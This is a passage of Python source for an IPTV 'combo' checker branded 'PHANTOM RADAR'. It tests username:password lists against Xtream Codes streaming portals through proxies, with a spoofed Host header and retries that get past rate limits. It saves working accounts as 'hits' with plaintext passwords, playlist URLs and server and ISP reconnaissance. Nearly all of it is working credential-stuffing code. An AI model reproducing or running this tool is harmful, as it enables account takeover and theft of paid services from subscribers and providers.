IMAGE_FAIL_CODES = {401, 456, 457, 458, 459, 503, 511, 512}
IMAGE_TEST_STREAM = "5972"


def _translate_image(code_or_text):
    s = str(code_or_text or '')
    try:
        n = int(''.join(ch for ch in s.split()[0] if ch.isdigit()) or 0)
    except Exception:
        n = 0
    if n in IMAGE_SUCCESS_CODES:
        return '🅸🅼🅰️🅶🅴 ☑️'
    if n in IMAGE_FAIL_CODES:
        return '🅽🅾 🅸🅼🅰️🅶🅴 ❎'
    low = s.lower()
    if 'content not subscribed' in low:
        return '🅽🅾 🅸🅼🅰️🅶🅴 ❎'
    if 200 <= n < 500:
        return '🅸🅼🅰️🅶🅴 ☑️'
    return f'❔ {n or s[:6]}'


def test_image_stream(portal, user, pwd, proxy=None,
                      stream_id=IMAGE_TEST_STREAM, use_cloudfront=False):
    u = url_encode(user)
    p = url_encode(pwd)
    url = f"http://{portal}/live/{u}/{p}/{stream_id}.ts"
    try:
        r = _do_get_mag(
            url,
            timeout=10,
            stream=True,
            proxy=proxy,
            use_cloudfront_host=use_cloudfront)
        if r is None:
            return ('-', 'NO RESPONSE')
        code = r.status_code
        try:
            body_snip = ''
            try:
                it = r.iter_content(chunk_size=2048)
                chunk = next(it, b'') or b''
                body_snip = chunk[:512].decode('utf-8', 'ignore')
            except Exception:
                body_snip = ''
            try:
                r.close()
            except Exception:
                pass
            tag = _translate_image(code)
            if code in IMAGE_FAIL_CODES or 'Content Not Subscribed' in body_snip:
                return (tag, f'HTTP {code} (blocked)')
            return (tag, f'HTTP {code}')
        except Exception:
            return (_translate_image(code), f'HTTP {code}')
    except Exception as e:
        return ('-', f'ERR {type(e).__name__}')


def _detect_vpn_need(portal, user, pwd, dns=None):
    dns = dns or {}
    return ('-', '-', (dns.get('city', '-') or '-'),
            (dns.get('country', '-') or '-'), '-')


def _detect_player_compat(has_xtream_api, has_m3u, portal):
    out = []
    if has_xtream_api:
        out.append(('TiviMate', 'YES', 'Add playlist > Xtream Codes API'))
        out.append(('iMPlayer', 'YES', 'Use Xtream Codes login'))
        out.append(('OTT Navigator', 'YES', 'Add provider > Xtream Codes'))
        out.append(('Smarters Pro', 'YES', 'Select Xtream Codes API'))
        out.append(('XCIPTV', 'YES', 'Xtream Codes API login'))
        out.append(
            ('Perfect Player',
             'YES' if has_m3u else 'M3U only',
             'Use M3U URL if no Xtream'))
        out.append(
            ('VLC',
             'YES' if has_m3u else 'Xtream only',
             'Media > Open Network Stream'))
        out.append(
            ('Kodi (PVR IPTV)',
             'YES' if has_m3u else 'M3U only',
             'Use M3U URL'))
    elif has_m3u:
        out.append(('TiviMate', 'YES (M3U)', 'Add playlist > M3U URL'))
        out.append(('iMPlayer', 'YES (M3U)', 'Add M3U playlist URL'))
        out.append(('OTT Navigator', 'YES (M3U)', 'Add provider > M3U URL'))
        out.append(('Smarters Pro', 'YES (M3U)', 'Select M3U URL'))
        out.append(('Perfect Player', 'YES', 'M3U URL'))
        out.append(('VLC', 'YES', 'Open Network Stream'))
        out.append(('Kodi (PVR IPTV)', 'YES', 'Use M3U URL'))
    else:
        out.append(('ALL', 'UNKNOWN', 'No working playlist/API detected'))
    return out


def verify_playlist(portal, username, password, proxy=None):
    endpoints = [("http", f"http://{portal}/get.php?username={username}&password={password}&type=m3u_plus"),
                 ("http",
                  f"http://{portal}/get.php?username={username}&password={password}&type=m3u"),
                 ("https",
                  f"https://{portal}/get.php?username={username}&password={password}&type=m3u_plus"),
                 ("https", f"https://{portal}/get.php?username={username}&password={password}&type=m3u")]
    for _, url in endpoints:
        r = None
        try:
            r = _do_get(url, timeout=15, stream=True, proxy=proxy)
            if r is None or r.status_code != 200:
                try:
                    if r is not None:
                        r.close()
                except Exception:
                    pass
                continue
            chunk = b''
            try:
                for c in r.iter_content(chunk_size=16384):
                    chunk += c
                    if b'#EXTINF' in chunk:
                        break
                    if len(chunk) >= 262144:
                        break
            except Exception:
                try:
                    chunk = (r.content or b'')[:262144]
                except Exception:
                    chunk = b''
            try:
                r.close()
            except Exception:
                pass
            if b'#EXTINF' in chunk:
                return True
        except Exception:
            try:
                if r is not None:
                    r.close()
            except Exception:
                pass
            continue
    return False


def _count_m3u_channels(portal, user, pwd, proxy=None,
                        max_bytes=4 * 1024 * 1024):
    out = {
        'live': 0,
        'vod': 0,
        'series': 0,
        'total': 0,
        'groups_live': set(),
        'groups_vod': set(),
        'groups_series': set()}
    urls = [f"http://{portal}/get.php?username={user}&password={pwd}&type=m3u_plus",
            f"https://{portal}/get.php?username={user}&password={pwd}&type=m3u_plus"]
    for url in urls:
        try:
            r = _do_get(url, timeout=20, stream=True, proxy=proxy)
            if r is None or r.status_code != 200:
                try:
                    if r is not None:
                        r.close()
                except Exception:
                    pass
                continue
            buf = b''
            try:
                for chunk in r.iter_content(chunk_size=65536):
                    if not chunk:
                        continue
                    buf += chunk
                    if len(buf) >= max_bytes:
                        break
            except Exception:
                pass
            try:
                r.close()
            except Exception:
                pass
            if b'#EXTINF' not in buf:
                continue
            text = buf.decode('utf-8', 'ignore')
            cur_group = ''
            for line in text.splitlines():
                line = line.strip()
                if line.startswith('#EXTINF'):
                    out['total'] += 1
                    m = re.search(r'group-title="([^"]*)"', line)
                    cur_group = (m.group(1) if m else '').lower()
                    if any(k in cur_group for k in (
                            'movie', 'vod', 'film', 'cinema')):
                        out['vod'] += 1
                        out['groups_vod'].add(cur_group)
                    elif any(k in cur_group for k in ('series', 'show', 'serie', 'tv show')):
                        out['series'] += 1
                        out['groups_series'].add(cur_group)
                    else:
                        out['live'] += 1
                        out['groups_live'].add(cur_group)
            if out['total'] > 0:
                return out
        except Exception:
            continue
    return out


def fetch_categories_and_counts(portal, user, pwd, proxy=None):
    result = {
        'live_cats': [],
        'vod_cats': [],
        'series_cats': [],
        'live_streams': 0,
        'vod_streams': 0,
        'series_total': 0}
    base = f"http://{portal}/player_api.php?username={user}&password={pwd}"

    def _cats(action):
        r = None
        try:
            _hdrs = _headers()
            _hdrs['Host'] = CLOUDFRONT_HOST_OVERRIDE
            _hdrs['Connection'] = 'Keep-Alive'
            r = _do_get(
                f"{base}&action={action}",
                timeout=15,
                proxy=proxy,
                headers=_hdrs)
            if r is None or r.status_code >= 500:
                r = _do_get(f"{base}&action={action}", timeout=15, proxy=proxy)
            if r is None or r.status_code != 200:
                return []
            data = r.json()
            if isinstance(data, list):
                return [str(i.get('category_name') or i.get('name') or '').strip()
                        for i in data if isinstance(i, dict) and (i.get('category_name') or i.get('name'))]
        except Exception:
            pass
        finally:
            try:
                if r is not None:
                    r.close()
            except Exception:
                pass
        return []

    def _count(action):
        r = None
        try:
            _hdrs = _headers()
            _hdrs['Host'] = CLOUDFRONT_HOST_OVERRIDE
            _hdrs['Connection'] = 'Keep-Alive'
            r = _do_get(
                f"{base}&action={action}",
                timeout=20,
                proxy=proxy,
                headers=_hdrs)
            if r is None or r.status_code >= 500:
                r = _do_get(f"{base}&action={action}", timeout=20, proxy=proxy)
            if r is None or r.status_code != 200:
                return 0
            data = r.json()
            if isinstance(data, list):
                return len(data)
        except Exception:
            pass
        finally:
            try:
                if r is not None:
                    r.close()
            except Exception:
                pass
        return 0
    result['live_cats'] = _cats('get_live_categories')
    result['vod_cats'] = _cats('get_vod_categories')
    result['series_cats'] = _cats('get_series_categories')
    result['live_streams'] = _count('get_live_streams')
    result['vod_streams'] = _count('get_vod_streams')
    result['series_total'] = _count('get_series')
    if result['live_streams'] == 0 or result['vod_streams'] == 0 or result['series_total'] == 0:
        try:
            m3u_counts = _count_m3u_channels(portal, user, pwd, proxy)
            if m3u_counts['total'] > 0:
                if result['live_streams'] == 0 and m3u_counts['live'] > 0:
                    result['live_streams'] = m3u_counts['live']
                if result['vod_streams'] == 0 and m3u_counts['vod'] > 0:
                    result['vod_streams'] = m3u_counts['vod']
                if result['series_total'] == 0 and m3u_counts['series'] > 0:
                    result['series_total'] = m3u_counts['series']
                if result['live_streams'] == 0 and m3u_counts['total'] > 0 and result['vod_streams'] == 0 and result['series_total'] == 0:
                    result['live_streams'] = m3u_counts['total']
                if result['live_streams'] == 0 and m3u_counts['total'] > 0:
                    sub = result['vod_streams'] + result['series_total']
                    if sub < m3u_counts['total']:
                        result['live_streams'] = m3u_counts['total'] - sub
            if not result['live_cats'] and m3u_counts['groups_live']:
                result['live_cats'] = sorted(
                    g for g in m3u_counts['groups_live'] if g)
            if not result['vod_cats'] and m3u_counts['groups_vod']:
                result['vod_cats'] = sorted(
                    g for g in m3u_counts['groups_vod'] if g)
            if not result['series_cats'] and m3u_counts['groups_series']:
                result['series_cats'] = sorted(
                    g for g in m3u_counts['groups_series'] if g)
        except Exception:
            pass
    return result


def check_combo(portal, user, pwd, proxy=None):
    url = f"http://{portal}/player_api.php?username={ url_encode(user)}&password={ url_encode(pwd)}"
    r = None
    try:
        _hdrs = _headers()
        _hdrs['Host'] = CLOUDFRONT_HOST_OVERRIDE
        _hdrs['Connection'] = 'Keep-Alive'
        _hdrs['Accept-Encoding'] = 'gzip, deflate'
        r = _do_get(url, timeout=10, proxy=proxy, headers=_hdrs)
        if r is None or r.status_code >= 500:
            r = _do_get(url, timeout=10, proxy=proxy)
        if r is not None and r.status_code == 429:
            _ban_record(portal, 429)
            _time.sleep(_random.uniform(1.5, 3.0))
            try:
                r = _do_get(url, timeout=12, proxy=proxy, headers=_hdrs)
            except Exception:
                pass
            if r is None or r.status_code == 429:
                with STATE_LOCK:
                    STATE['status_code'] = '429'
                return ('error', r)
        if r is not None and r.status_code in (403, 503):
            _ban_record(portal, r.status_code)
        elif r is not None and r.status_code == 200:
            _ban_record(portal, 200)  # reset streak
        with STATE_LOCK:
            STATE['status_code'] = str(r.status_code)
        if r.status_code != 200:
            return ('invalid', r)
        if not is_hit_valid(r):
            return ('invalid', r)
        return ('valid', r)
    except _requests.exceptions.Timeout:
        with STATE_LOCK:
            STATE['status_code'] = 'TIMEOUT'
            STATE['errors'] += 1
        _err_add(f"TIMEOUT {user}:{pwd}")
        log_scan_error(portal, 'TIMEOUT', f"{user}:{pwd}")
        try:
            _retry_enqueue(portal, f"{user}:{pwd}", 'TIMEOUT')
        except Exception:
            pass
        return ('error', None)
    except _requests.exceptions.ConnectionError as _e:
        with STATE_LOCK:
            STATE['status_code'] = 'CONN'
            STATE['errors'] += 1
        _err_add(f"CONN {user}:{pwd}")
        log_scan_error(portal, 'CONN', f"{user}:{pwd} -> {_e}")
        try:
            _retry_enqueue(portal, f"{user}:{pwd}", 'CONN')
        except Exception:
            pass
        return ('error', None)
    except Exception as _e:
        with STATE_LOCK:
            STATE['status_code'] = 'ERR'
            STATE['errors'] += 1
        _err_add(f"ERR {type(_e).__name__}")
        log_scan_error(
            portal, 'EXC', f"{user}:{pwd} -> {type(_e).__name__}: {_e}")
        return ('error', None)


def _is_unlimited_date(val):
    """Return True if the value represents 'unlimited/lifetime'."""
    try:
        s = str(val).strip().lower()
        return s in ('lifetime', 'unlimited', '-1',
                     'forever', 'permanent', 'infinite')
    except Exception:
        return False


def _ts(val, fmt='%d.%m.%Y', default='LIFETIME'):
    try:
        if val is None:
            return default
        if _is_unlimited_date(val):
            return 'UNLIMITED'
        s = str(val).strip().lower()
        if s in ('', '0', 'none', 'null', 'false'):
            return default
        try:
            n = int(float(s))
            if n > 0:
                dt = _dt.datetime.fromtimestamp(n)
                if 1990 <= dt.year <= 2100:
                    return dt.strftime(fmt)
        except (ValueError, TypeError):
            pass
        try:
            _parsed_ts = _parse_to_timestamp(val)
            if _parsed_ts is not None:
                dt = _dt.datetime.fromtimestamp(_parsed_ts)
                if 1990 <= dt.year <= 2100:
                    return dt.strftime(fmt)
        except Exception:
            pass
        return default
    except Exception:
        return default


def build_category_block(cats, label):
    if not cats:
        return [f"  (no {label} categories)"]
    g = group_by_country(cats)
    out = []
    for lbl, lst in sorted(
            g.items(), key=lambda kv: (kv[0] == 'Other', kv[0])):
        flag, _ = detect_country_flag(lst[0]) if lst else ('', '')
        out.append(
            f"  [{flag}] {lbl}  ({len(lst)})" if flag else f"  [--] {lbl}  ({len(lst)})")
        for c in lst:
            f, _ = detect_country_flag(c)
            out.append(f"    [{f}] {c}" if f else f"    {c}")
    return out


def build_hit_text(portal, user, pwd, exp, info, cats, cs_enabled, proxy_label,
                   dns=None, user_status='UNKNOWN', vpn_label='UNKNOWN', vpn_reason='',
                   players=None, has_xtream=True, has_m3u=True, side_hosts=None,
                   left_days='-', image_status='-', image_detail='-', tv_list=''):
    if STATE.get('compact_hits', False):
        return _build_compact_m3u_hit(portal, user, pwd, exp, info, cats, cs_enabled,
                                      proxy_label, dns, user_status, vpn_label, vpn_reason,
                                      left_days, image_status, image_detail, has_xtream, has_m3u)
    ls = cats.get('live_streams', 0)
    vs = cats.get('vod_streams', 0)
    ss = cats.get('series_total', 0)
    lc = cats.get('live_cats', [])
    vc = cats.get('vod_cats', [])
    sc_ = cats.get('series_cats', [])
    allc = lc + vc + sc_
    pflags = []
    seen = set()
    for c in allc:
        f, l = detect_country_flag(c)
        if f and l not in seen:
            seen.add(l)
            pflags.append((f, l))
    flag_banner = ' '.join(f[0] for f in pflags) if pflags else '—'
    m3u = f"http://{portal}/get.php?username={user}&password={pwd}&type=m3u_plus"
    epg = f"http://{portal}/xmltv.php?username={user}&password={pwd}"
    api = f"http://{portal}/player_api.php?username={user}&password={pwd}"
    dns = dns or {}
    players = players or []
    BAR = '  # ════════════════════════════════════════════════════════════════'
    out = [BAR,
           '   📡 PHANTOM RADAR  —  REAL HIT (Bay: Entertainmet)',
           f'        SCANNER: {SCANNER_USER}', f'        {AUTHOR_LINE}',
           f'            {MOTTO}', f'        𝐌𝐎𝐈𝐒𝐄𝐒 𝐈𝐒𝐀𝐈𝐀𝐇 RECON  {VERSION_DISPLAY}', BAR,
           f'  [CAPTURED]        { _dt.datetime.now().strftime("%d.%m.%Y %H:%M:%S")}',
           f'  [CLOUDSCRAPER]    {"ENABLED ✓" if cs_enabled else "DISABLED"}',
           f'  [PROXY]           {proxy_label}',
           f'  [VPN]             { "ENABLED · " + str( STATE.get( "vpn_country", "??")) if STATE.get("vpn_enabled") else "DISABLED"}',
           f'  [MIXED POOL]      {len(_PROXY_LIST)} proxies available',
           f'  [USER STATUS]     {user_status}',
           f'  [VPN REQUIRED]    {vpn_label}  ({vpn_reason})',
           f'  [FLAG STYLE]      {flag_style().upper()}', '',
           '  ─── CREDENTIALS ───',
           f'  PORTAL DNS:       {portal}', f'  PORTAL URL:       http://{portal}/c/',
           f'  USERNAME:         {user}', f'  PASSWORD:         {pwd}',
           f'  EXPIRY:           {_ts(exp, "%d.%m.%Y", "UNLIMITED")}',
           f'  XTREAM API:       {api}', f'  M3U URL:          {m3u}', f'  EPG URL:          {epg}',
           f'  M3U (no type):    http://{portal}/get.php?username={user}&password={pwd}&type=m3u',
           f'  PLAY (live TS):   http://{portal}/live/{user}/{pwd}/5972.ts',
           f'  IMAGE STATUS:     {image_status}   ({image_detail})',
           f'  LEFT DAYS:        {left_days}']
    if info.get('active_cons') is not None and info.get(
            'max_connections') is not None:
        out.append(
            f'  CONNECTIONS:      {info.get("active_cons")}/{info.get("max_connections")}')
    if info.get('created_at') is not None:
        out.append(
            f'  CREATED:          {_ts(info.get("created_at"), "%d.%m.%Y %H:%M", "—")}')
    if info.get('is_trial') is not None:
        try:
            out.append(
                f'  TRIAL:            { "YES" if int( info.get("is_trial")) else "NO"}')
        except Exception:
            pass
    if tv_list:
        out.append('')
        out.append('  ─── TV LIST (categories, flag-decorated) ───')
        out.append('  ' + str(tv_list)[:2000])
    out += ['', '  ─── CONTENT SUMMARY ───',
            f'  LIVE TV CHANNELS: {ls}', f'  VOD / MOVIES:     {vs}',
            f'  TV SHOWS/SERIES:  {ss}', f'  LIVE CATEGORIES:  {len(lc)}',
            f'  VOD CATEGORIES:   { len(vc)}', f'  SERIES CATEGORIES:{ len(sc_)}',
            f'  COUNTRIES FOUND:  {flag_banner}']
    if dns:
        out += ['', '  ─── SERVER / DNS INTEL ───',
                f'  HOSTNAME:         {dns.get("hostname", "—")}',
                f'  IP ADDRESS:       {dns.get("ip", "—")}',
                f'  REVERSE DNS:      {dns.get("reverse", "—")}',
                f'  STATUS:           {dns.get("status", "—")}',
                f'  HTTP CODE:        {dns.get("status_code", "—")}',
                f'  HTTP SERVER:      {dns.get("server_hdr", "—")}',
                f'  PING:             {dns.get("ping_ms", "—")} ms',
                f'  PORT 80:          { "UP" if dns.get("http_port") else "DOWN"}',
                f'  PORT 443:         { "UP" if dns.get("https_port") else "DOWN"}',
                f'  CLOUDFLARE:       { "YES" if dns.get("cloudflare") else "NO"}',
                f'  COUNTRY:          { dns.get( "country", "—")} ({ dns.get( "country_code", "")})',
                f'  REGION:           {dns.get("region", "—")}',
                f'  CITY:             {dns.get("city", "—")}',
                f'  TIMEZONE:         {dns.get("timezone", "—")}',
                f'  ISP:              {dns.get("isp", "—")}',
                f'  ASN:              {dns.get("asn", "—")}',
                f'  AS NAME:          {dns.get("asname", "—")}']
        tls = dns.get('tls') or {}
        if tls:
            out += [f'  TLS ISSUER ORG:   {tls.get("issuer_o", "—")}',
                    f'  TLS ISSUER CN:    {tls.get("issuer_cn", "—")}',
                    f'  TLS NOT BEFORE:   {tls.get("not_before", "—")}',
                    f'  TLS NOT AFTER:    {tls.get("not_after", "—")}']
    if side_hosts:
        out += ['', '  ─── SIDE DNS / PANEL HOSTS (same IP) ───', '  ' + '─' * 60,
                f'  {"HOST":<32} {"IP":<15} {"PORT":<5} STATUS']
        for h in side_hosts[:32]:
            status = 'ONLINE' if h.get('online') else 'OFFLINE'
            out.append(f'  {h.get("host", "-"):<32} {h.get("ip", "-"):<15} {str(h.get("port", "-")):<5} {status}')
        out.append('  ' + '─' * 60)
        out.append('  SIDE PANEL INTEL:')
        for h in side_hosts[:32]:
            if not h.get('online'):
                continue
            out.append(f'  • {h.get("host", "-")}')
            out.append(f'      IP: {h.get("ip", "-")}  Country: {h.get("country", "-")}  '
                       f'City: {h.get("city", "-")}  TZ: {h.get("timezone", "-")}')
            out.append(f'      ISP: {h.get("isp", "-")}  '
                       f'Cloudflare: {"YES" if h.get("cloudflare") else "NO"}')
        online_n = sum(1 for h in side_hosts if h.get('online'))
        out.append('  ' + '─' * 60)
        out.append(
            f'  SIDE PANELS: { len(side_hosts)} found  |  ONLINE: {online_n}  |  OFFLINE: { len(side_hosts) - online_n}')
    out += ['', '  ─── PLAYER COMPATIBILITY ───', '  ' + '─' * 60]
    for name, verdict, note in players:
        out.append(f'  {name:<18} {verdict:<14} {note}')
    out.append('  ' + '─' * 60)
    out.append(f'  XTREAM CODES API : {"YES" if has_xtream else "NO"}')
    out.append(f'  M3U PLAYLIST     : {"YES" if has_m3u else "NO"}')
    if pflags:
        out += ['', '  ─── COUNTRY LIST ───'] + \
            [f'    [{f}] {l}' for f, l in pflags]
    out += ['', '  ─── LIVE TV CHANNELS ───'] + \
        build_category_block(lc, 'Live')
    out += ['', '  ─── VOD / MOVIES ───'] + build_category_block(vc, 'VOD')
    out += ['', '  ─── TV SHOWS / SERIES ───'] + \
        build_category_block(sc_, 'Series')
    out += ['', BAR, f'  END OF REPORT — {AUTHOR_LINE}', BAR, '']
    return '\n'.join(out)


def save_hit(hit_file, text):
    try:
        _nick = STATE.get('nickname', '')
        _suffix = f"\n  [NICK]  {_nick}" if _nick else ''
        with open(hit_file, 'a', encoding='utf-8', errors='ignore') as f:
            f.write(text.strip() + _suffix + '\n\n')
        return True
    except Exception as e:
        safe_print(f"{RED}[!] Failed to save hit: {e}{RST}")
        return False


def worker(chunk, tid):
    try:
        _worker_run(chunk, tid)
    except Exception as e:
        try:
            log_scan_error(
                STATE.get(
                    'portal',
                    '?'),
                'WORKER',
                f"tid={tid}: { type(e).__name__}: {e}")
        except Exception:
            pass


# ═══ HIT ENRICHMENT — background queue so workers stay hot ═══
_ENRICH_QUEUE = _queue.Queue(maxsize=500)
_ENRICH_WORKERS = []
_ENRICH_STOP = _threading.Event()


def _enrich_worker():
    """Consumes hit enrichment jobs from queue — does NOT block scanners."""
    while not _ENRICH_STOP.is_set() and not EXIT_FLAG.is_set():
        try:
            job = _ENRICH_QUEUE.get(timeout=0.4)
        except _queue.Empty:
            continue
        except Exception:
            _time.sleep(0.1)
            continue
        if job is None:
            break
        try:
            kind = job.get('kind')
            if kind == 'm3u':
                _enrich_m3u_hit(job)
            elif kind == 'mac':
                _enrich_mac_hit(job)
        except Exception:
            try:
                log_scan_error(job.get('portal', '?'), 'ENRICH',
                               f"kind={job.get('kind')} err={_traceback.format_exc()[:200]}")
            except Exception:
                pass


def _start_enrichment_workers(n=8):
    global _ENRICH_WORKERS
    if _ENRICH_WORKERS and all(t.is_alive() for t in _ENRICH_WORKERS):
        return
    _ENRICH_STOP.clear()
    _ENRICH_WORKERS = []
    for i in range(n):
        t = _threading.Thread(
            target=_enrich_worker,
            daemon=True,
            name=f"enrich-{i}")
        t.start()
        _ENRICH_WORKERS.append(t)



_STATE_WRITE_LOCK = _threading.Lock()
_NIGHTFALL_STATE_CACHE = {}


def _save_nightfall_state(json_path, txt_path, new_hit,
                          new_content, is_mac=False):
    with _STATE_WRITE_LOCK:
        return _save_nightfall_state_impl(json_path, txt_path, new_hit, new_content, is_mac)


def _save_nightfall_state_impl(json_path, txt_path, new_hit,
                                new_content, is_mac=False):
    # ═══ FIX: In-memory cache prevents massive disk I/O lags ═══
    if json_path not in _NIGHTFALL_STATE_CACHE:
        state = {"hits": [], "content": {"live": [], "vod": [], "series": []}}
        _state_loaded = False
        if _C.path.exists(json_path):
            try:
                with open(json_path, 'r', encoding='utf-8') as f:
                    state = _json.load(f)
                _state_loaded = True
            except Exception:
                pass
        if not _state_loaded:
            try:
                import gzip as _gz_load
                _gzp = json_path + '.gz'
                if _C.path.exists(_gzp):
                    with _gz_load.open(_gzp, 'rt', encoding='utf-8') as f:
                        state = _json.load(f)
            except Exception:
                pass
        _NIGHTFALL_STATE_CACHE[json_path] = state
    else:
        state = _NIGHTFALL_STATE_CACHE[json_path]

    key = new_hit.get(
        'mac', '') if is_mac else f"{ new_hit.get('user')}:{ new_hit.get('pwd')}"
    state['hits'] = [
        h for h in state['hits'] if (
            h.get(
                'mac',
                '') if is_mac else f"{ h.get('user')}:{ h.get('pwd')}") != key]
    state['hits'].append(new_hit)

    if new_content:
        for k in ('live', 'vod', 'series'):
            if k in new_content:
                state['content'].setdefault(k, [])
                state['content'][k].extend(new_content[k])
                state['content'][k] = list(dict.fromkeys(state['content'][k]))

    now = _time.time()
    active = []
    expired = []
    for h in state['hits']:
        exp_ts = h.get('exp_ts', 0)
        if exp_ts > now or exp_ts == 9999999999 or exp_ts == 9999999998:
            active.append(h)
        else:
            expired.append(h)

    active.sort(key=lambda x: x.get('exp_ts', 0), reverse=True)
    expired.sort(key=lambda x: x.get('exp_ts', 0), reverse=True)

    lines = []
    lines.append(
        "╔════════════════════════════════════════════════════════════════════╗")
    lines.append(
        "║  📡 PHANTOM RADAR — OFFICIAL RECON REPORT (Bay: Entertainmet)     ║")
    lines.append(
        "║  👑 ❖ 𝐌𝐎𝐈𝐒𝐄𝐒 𝐈𝐒𝐀𝐈𝐀𝐇 ❖ 👑                                         ║")
    lines.append(
        "╚════════════════════════════════════════════════════════════════════╝")
    lines.append(
        f"  TOTAL HITS: { len( state['hits'])}  |  ACTIVE: { len(active)}  |  EXPIRED: { len(expired)}")
    lines.append(
        "════════════════════════════════════════════════════════════════════")
    lines.append("")

    def _fmt_h(h):
        out = []
        out.append(f"▶ 📡 PORTAL: {h.get('portal')}")
        if is_mac:
            out.append(f"  🪖 MAC: {h.get('mac')}")
        else:
            out.append(f"  👤 USERNAME: {h.get('user')}")
            out.append(f"  🔑 PASSWORD: {h.get('pwd')}")
        out.append(f"  ⏳ EXPIRY: {h.get('expiry')}")
        # Connections — show active/max whenever max is known
        try:
            _mc = h.get('max_connections')
            _ac = h.get('active_cons')
            _mc_i = None
            _ac_i = 0
            if _mc is not None and str(_mc).strip() not in ('', '-', 'None', 'null'):
                try:
                    _mc_i = int(str(_mc).strip())
                except Exception:
                    _mc_i = None
            if _ac is not None and str(_ac).strip() not in ('', '-', 'None', 'null'):
                try:
                    _ac_i = int(str(_ac).strip())
                except Exception:
                    _ac_i = 0
            if _ac_i < 0:
                _ac_i = 0
            if _mc_i is not None:
                out.append(f"  👥 CONNECTIONS: {_ac_i}/{_mc_i}")
        except Exception:
            pass
        if h.get('xtream'):
            out.append(f"  🎯 XTREAM API: {h.get('xtream')}")
        if h.get('m3u'):
            out.append(f"  🔗 M3U URL: {h.get('m3u')}")
        if h.get('epg'):
            out.append(f"  📺 EPG URL: {h.get('epg')}")
        _d = h.get('dns') or {}
        if _d and _d.get('ip') and _d.get('ip') != '-':
            _dns_cc = (_d.get('country_code') or '').upper()
            _dns_flag = _cc_to_flag(_dns_cc)
            _dns_flag_str = f"{_dns_flag} " if _dns_flag else ""
            out.append(
                f"  🌐 DNS SERVER: {_d.get('ip', '-')} · "
                f"{_dns_flag_str}{_d.get('country', '-')} · "
                f"{_d.get('city', '-')} · "
                f"ISP: {_d.get('isp', '-')}"
            )
        out.append(
            "  ────────────────────────────────────────────────────────────────")
        return out

    for h in active:
        lines.extend(_fmt_h(h))

    if expired:
        lines.append("")
        lines.append("⚠ ——— EXPIRED / DUPLICATE HITS ——— ⚠")
        lines.append("")
        for h in expired:
            lines.extend(_fmt_h(h))

    # ═══════════════════════════════════════════════════════════════════
    # COUNTRIES FOUND — full list with flags (survives compact mode)
    # ═══════════════════════════════════════════════════════════════════
    _all_countries = {}
    for _cat in ("live", "vod", "series"):
        for _item in state['content'].get(_cat, []):
            _f, _lbl = detect_country_flag(_item)
            if _lbl:
                _all_countries[_lbl] = _all_countries.get(_lbl, 0) + 1
    # Add portal DNS country (from every saved hit)
    try:
        for _h in state['hits']:
            _hdns = _h.get('dns') or {}
            _hdcc = (_hdns.get('country_code') or '').upper()
            if _hdcc:
                # Primary: ISO code map ('GB' → 'UK', 'US' → 'USA')
                _dns_label = ISO_CC_TO_LABEL.get(_hdcc, '')
                # Fallback: scan rules (some codes match directly)
                if not _dns_label:
                    for _rx, _emoji, _code, _lbl in COUNTRY_RULES:
                        if _code == _hdcc or _lbl.upper() == _hdcc:
                            _dns_label = _lbl
                            break
                if _dns_label:
                    _all_countries.setdefault(_dns_label, 0)
    except Exception:
        pass

    lines.append("")
    lines.append("╔════════════════════════════════════════════════════════════════════╗")
    lines.append("║  🌍 COUNTRIES FOUND IN CONTENT · DNS · FULL COUNTRY LIST             ║")
    lines.append("╚════════════════════════════════════════════════════════════════════╝")
    lines.append("")
    _rows_written = 0
    _remaining = dict(_all_countries)
    for _eng in ENGLISH_COUNTRY_PRIORITY:
        if _eng in _remaining:
            _fl = COUNTRY_LABEL_FLAGS.get(_eng, '')
            _cnt = _remaining.pop(_eng)
            _cnt_str = f" ({_cnt} categories)" if _cnt > 0 else " (DNS)"
            lines.append(f"  {_fl} {_eng}{_cnt_str}")
            _rows_written += 1
    for _lbl, _cnt in sorted(_remaining.items()):
        _fl = COUNTRY_LABEL_FLAGS.get(_lbl, '🌐')
        _cnt_str = f" ({_cnt} categories)" if _cnt > 0 else " (DNS)"
        lines.append(f"  {_fl} {_lbl}{_cnt_str}")
        _rows_written += 1
    if _rows_written == 0:
        lines.append("  (no countries detected in content or DNS)")
    lines.append("")

    _content_start = len(lines)

    lines.append("")
    lines.append(
        "╔════════════════════════════════════════════════════════════════════╗")
    lines.append(
        "║  🎬 CONTENT GROUPED BY COUNTRY (ENGLISH FIRST)                     ║")
    lines.append(
        "╚════════════════════════════════════════════════════════════════════╝")
    lines.append("")

    def _cat_icon(name):
        if not name:
            return "📺"
        n = str(name).lower()
        # ── Horror (highest priority — specific) ──
        if any(k in n for k in ('horror', 'scary', 'zombie', 'ghost',
                                'vampire', 'slasher', 'creepy', 'fear',
                                'nightmare', 'haunt', 'gore')):
            return "👻"
        # ── Adult ──
        if any(k in n for k in ('adult', 'xxx', '18+', 'erotic', 'porn',
                                'playboy', 'brazzers', 'hentai', 'onlyfans')):
            return "🔞"
        # ── Kids / Family / Cartoons ──
        if any(k in n for k in ('kid', 'child', 'cartoon', 'anime',
                                'disney', 'family', 'junior', 'baby',
                                'toddler', 'nick jr', 'nickelodeon',
                                'pbs kids', 'boomerang')):
            return "🧸"
        # ── Superhero ──
        if any(k in n for k in ('superhero', 'super hero', 'super-hero',
                                'marvel', 'dc universe', 'dc comics', 'heroes')):
            return "🦸‍♂️"
        # ── Western ──
        if any(k in n for k in ('western', 'cowboy', 'rodeo', 'frontier',
                                'wild west', 'spaghetti western')):
            return "🤠"
        # ── Sci-Fi ──
        if any(k in n for k in ('sci-fi', 'sci fi', 'science fiction',
                                'scifi', 'space', 'alien', 'robot',
                                'cyberpunk', 'futuristic', 'star wars',
                                'star trek')):
            return "🚀"
        # ── Fantasy ──
        if any(k in n for k in ('fantasy', 'magic', 'fairy', 'mermaid',
                                'unicorn', 'dragon', 'wizard', 'witch',
                                'myth', 'legend')):
            return "🦄"
        # ── Action ──
        if any(k in n for k in ('action', 'combat', 'military', 'shooter',
                                'shooting', 'war ', 'warfare', 'battle',
                                'martial arts', 'kung fu', 'ninja')):
            return "💥"
        # ── Disaster / Nature ──
        if any(k in n for k in ('disaster', 'nature', 'wildlife', 'animals',
                                'planet', 'earth ', 'ocean', 'sea ', 'shark')):
            return "🌪️"
        # ── Crime / Thriller / Mystery ──
        if any(k in n for k in ('thriller', 'crime', 'mystery', 'detective',
                                'police', 'csi', 'forensic', 'ncis',
                                'serial killer')):
            return "🚨"
        # ── Comedy ──
        if any(k in n for k in ('comedy', 'funny', 'sitcom', 'standup',
